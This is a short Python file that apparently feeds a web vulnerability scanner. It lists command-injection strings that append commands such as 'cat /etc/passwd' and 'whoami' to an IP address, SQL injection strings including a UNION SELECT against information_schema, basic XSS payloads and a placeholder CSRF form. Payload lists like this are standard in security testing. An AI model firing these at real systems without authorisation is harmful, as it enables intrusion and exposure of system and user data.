payloadmain = "142.250.193.142"
commandinjectionpayloads = [
    payloadmain + " && whoami",
    payloadmain + " && pwd",
    payloadmain + " && cat /etc/passwd",
    payloadmain + " && ls",
    payloadmain + " && ifconfig",
    payloadmain + " && ps aux",
    payloadmain + " && hostname",
    payloadmain + " && w",
    payloadmain + " && ls -la",
    payloadmain + " && uname -a",
    payloadmain + " && ping -c 4 google.com"
]
csrfattackpayload={
    "a":"a",
    "b":"b",
    "c":"c",
    "d":"d",
    "1":"1",
}
sqlinjectionpayloads = [
    '1','2','3',"' OR '1'='1' --", "' OR '2'='2' #","' OR 'a'='a' --", "UNION SELECT column_name, table_name FROM information_schema.columns WHERE table_name='users' --"
]
xsspayloads = ["<script>alert('XSS');</script>", "<img src='x' onerror='alert(1)'>",  "<iframe src='javascript:alert(1)'>", "<a href='javascript:alert(1)'>Click me</a>",
               "<script>eval('alert(XSS)')</script>"]
